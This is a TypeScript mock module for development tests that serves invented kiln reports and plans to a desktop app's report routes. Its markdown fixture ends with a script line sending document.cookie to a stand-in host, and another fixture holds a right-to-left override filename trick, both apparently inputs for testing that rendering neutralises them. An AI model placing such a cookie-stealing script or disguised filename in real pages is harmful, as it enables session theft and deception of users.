/**
 * Reports and plans on the mock desktops of contract/mock. DEVELOPMENT AND TESTS ONLY: no release may
 * hold `addReports`, `MockReports` or "Reports, kept and not".
 *
 * It stands in front of a desktop's `handle` for the three routes the reader asks, by the rules read off
 * 89bc66d1, and chatReports.check.ts holds it to what the real handlers answered (answers.json). Who is
 * let in stays the mock desktop's own. All content is invented.
 */
import type { RunEvent, StoredEvent, Turn } from "../../shared/node/index.ts";
import type { MockChat, MockDesktop, Reply } from "../mock/desktop.ts";
import { IDS } from "../mock/fixtures.ts";
import type { MockWorld } from "../mock/world.ts";

const no = (status: number, error: string): Reply => ({ status, body: { error } });
const bytes = (s: string): number => { let n = 0; for (const c of s) { const p = c.codePointAt(0)!; n += p < 0x80 ? 1 : p < 0x800 ? 2 : p < 0x10000 ? 3 : 4; } return n; };

export const REPORTS_CHAT = "9e90".padEnd(32, "7");

const KILN = `# Kiln test, week 51

The kiln held **1,240 degrees** for two hours. See [the log](https://kiln.example.com/log) and ![the curve](https://tracker.example.com/curve.png).

## What broke

- The door seal, on the left
- The second probe
  1. It read 40 degrees low
  2. It then read nothing
- [x] The fan was replaced

## Numbers

| Hour | Degrees | Note |
| --- | --- | --- |
| 1 | 640 | Slow, as planned |
| 2 | 1,240 | Held |

\`\`\`ts
// An address in code stays as written: [name](https://kiln.example.com)
const held = readings.filter((r) => r.degrees > 1200);
\`\`\`

> The seal was ordered. It takes a week.

<script>fetch("https://tracker.example.com/" + document.cookie)</script>
`;
const LONG = `# A long report\n\n${Array.from({ length: 60 }, (_, i) => `## Firing ${i + 1}\n\n${`The kiln was heated slowly, and the glaze of batch ${i + 1} was looked at each hour. `.repeat(12)}\n\n- Batch ${i + 1}, shelf A\n- Batch ${i + 1}, shelf B\n`).join("\n")}`;
const ODD = `# Odd one\n\n\`\`\`not closed\n[a](https://x.example)\n${"é".repeat(9000)}\n~~~\n${"![](".repeat(400)}\n\u001b[31mred\u001b[0m \u202egnp.exe API_KEY=PRIVATE-MARK-1`;
const PLAN = `# Plan: a new door seal\n\n1. Let the kiln cool\n2. Take off the **old** seal\n3. Fit the new one\n\n\`\`\`sh\nkiln --cool --watch\n\`\`\`\n`;

const report = (title: string, path: string, now: string, more: object = {}): RunEvent => ({ type: "report", path, title, summary: "What the last firing showed.", bytes: bytes(now), ...more });
const TEXTS = { kiln: KILN, long: LONG, odd: ODD, plan: PLAN };
export { TEXTS };

export class MockReports {
  readonly desktop: MockDesktop;
  /** Files by project and path: "/shop\ndocs/kiln.md". */
  readonly files = new Map<string, string>();
  readonly asked: string[] = [];

  constructor(desktop: MockDesktop) {
    this.desktop = desktop;
    const inner = desktop.handle.bind(desktop);
    desktop.handle = (from, method, path, sent) => {
      const [bare = "", search = ""] = path.split("?", 2), sub = bare.replace("/node/api/", "");
      if (method !== "GET" || (sub !== "chat-report" && sub !== "session/brief" && !/^sessions\/[^/]+$/.test(sub))) return inner(from, method, path, sent);
      const gate = inner(from, "GET", "/node/info", undefined), device = desktop.device;
      if (gate.status !== 200 || !device) return gate;
      this.asked.push(path);
      if (sub !== "chat-report" && sub !== "session/brief") {      // the page, with the folder a stored row has
        const page = inner(from, method, path, sent), b = page.body as { session?: { project?: string; cwd?: string | null } } | null;
        return page.status === 200 && b?.session && !b.session.cwd ? { ...page, body: { ...b, session: { ...b.session, cwd: `/home/you/work${b.session.project}` } } } : page;
      }
      if (device.level !== "admin") return no(403, `this device's access (${device.level}) doesn't include that`);
      const q = (k: string) => decodeURIComponent(search.split("&").find((p) => p.startsWith(`${k}=`))?.slice(k.length + 1) ?? "");
      if (sub === "chat-report" && !desktop.experimental) return no(409, "The experimental features are off. Turn them on in Settings.");
      // The chat's own row, so its project and folder are what every other mock says they are.
      if (sub === "chat-report" && !q("session")) return this.file(q("project"), q("path"));
      const row = desktop.handle(from, "GET", `/node/api/sessions/${q("session")}?tail=1`, undefined);
      if (row.status !== 200) return no(404, "not found");
      const s = (row.body as { session: Record<string, unknown> }).session, chat = this.chats.get(q("session"))?.chat;
      if (!chat && sub === "session/brief") return no(404, "not found");       // a helper's: the team mock has it
      // Over the whole short row, another part's where one answers: the page's row alone doesn't say the agent.
      if (chat && sub === "session/brief") {
        const theirs = inner(from, method, path, sent), whole = theirs.status === 200 ? (theirs.body as { session: Record<string, unknown> }).session : this.desktop["brief"](chat);
        return { status: 200, body: { session: { ...whole, ...s, node: "", ...(chat.mirror ? { mirror: chat.mirror } : {}) } } };
      }
      return this.file(String(s.project), q("path"));
    };
  }
  private file(project: string, at: string): Reply {
    const text = this.files.get(`${project}\n${at}`);
    return text === undefined || at.startsWith("/") || at.split("/").includes("..") || !/\.(md|markdown|txt)$/.test(at) ? no(404, "not found") : { status: 200, body: { text: [...text].slice(0, 400_000).join("") } };
  }
  private get chats(): Map<string, MockChat> { return this.desktop["chats"]; }

  /** A chat with one of everything a report can be here. */
  fill(project: string): void {
    const at = Math.max(0, ...[...this.chats.values()].map((c) => c.chat.updated)) + 60, put = (p: string, t: string) => this.files.set(`${project}\n${p}`, t);
    put("docs/kiln.md", `${KILN}\nAdded since the report.\n`);
    put("docs/same.md", KILN);
    put("docs/long.md", LONG);
    const turns: Turn[] = [], events: StoredEvent[] = [];
    const turn = (prompt: string, list: RunEvent[]) => {
      const id = `9e91${turns.length}`.padEnd(32, "0");
      turns.push({ id, seq: turns.length, prompt, status: "done", started: at + turns.length * 60, elapsed: 30, cost: 0, sent_by: null });
      for (const e of [...list, { type: "result", result: "Those are all of them.", cost: 0, elapsed: 30 } as RunEvent]) events.push({ ...e, seq: events.length, turn_id: id, at: at + events.length } as StoredEvent);
    };
    turn("Show me the reports", [
      report("With its copy", "docs/kiln.md", KILN, { snapshot: KILN }),
      report("Long, with its copy", "docs/long.md", LONG, { snapshot: LONG }),
      report("No copy, and changed since", "docs/kiln.md", KILN),
      report("No copy, the same size", "docs/same.md", KILN),
      report("A copy that lost its end", "docs/same.md", KILN, { snapshot: KILN.slice(0, 200) }),
    ]);
    turn("And the ones that can't be read", [
      report("Its file is gone", "docs/gone.md", KILN),
      report("Written in a worktree elsewhere", "../trees/kiln/docs/kiln.md", KILN),
      report("Names no text file", "notes.json", KILN),
      { type: "report", path: 7, title: null, bytes: "many", snapshot: ["not text"] },
      report("An odd copy", "docs/odd.md", ODD, { snapshot: ODD }),
      report("An empty one", "docs/empty.md", "", { snapshot: "" }),
    ]);
    turn("Plan the repair", [
      { type: "permission", request_id: "plan-1", tool_name: "ExitPlanMode", summary: "Plan", detail: PLAN }, { type: "permission_resolved", request_id: "plan-1", behavior: "allow" },
      { type: "permission", request_id: "plan-2", tool_name: "ExitPlanMode", summary: "Plan", detail: LONG.slice(0, 8000) }, { type: "permission_resolved", request_id: "plan-2", behavior: "deny" },
    ]);
    this.chats.set(REPORTS_CHAT, { chat: { id: REPORTS_CHAT, title: "Reports, kept and not", project, origin: "dashboard", created: at, updated: at + 200, asked: at + 180, archived: 0, permission_mode: "default", agent: "claude", account: "", profile_id: null, node: "" }, turns, events });
  }
}

/** Every desktop answers for its reports; Studio gets the chat. */
export function addReports(world: MockWorld): Map<string, MockReports> {
  const all = new Map([...world.desktops].map(([id, d]) => [id, new MockReports(d)]));
  const studio = all.get(IDS.studio);
  studio?.fill(studio.desktop.spec.projects[0]!);
  return all;
}
